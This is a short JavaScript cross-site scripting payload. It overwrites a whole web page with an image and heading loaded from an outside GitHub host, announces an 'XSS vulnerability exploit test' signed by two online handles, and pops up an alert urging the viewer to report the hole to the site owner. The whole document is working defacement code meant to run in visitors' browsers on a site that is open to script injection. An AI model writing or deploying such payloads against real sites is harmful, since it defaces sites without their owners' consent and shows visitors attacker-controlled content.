document.documentElement.innerHTML = `
<img src="https://raw.githubusercontent.com/oekcdn/oekcdn.github.io/refs/heads/main/public/media/images/c.jpg">
<h1>XSS vulnerability exploit test. @oekoff @ok05</h1>
<a href="https://raw.githubusercontent.com/oekcdn/oekcdn.github.io/refs/heads/main/c/c.js">View source code</a>
`;

alert("Please report this vulnerability to the site owner. Exploited by @oekoff @ok05.");
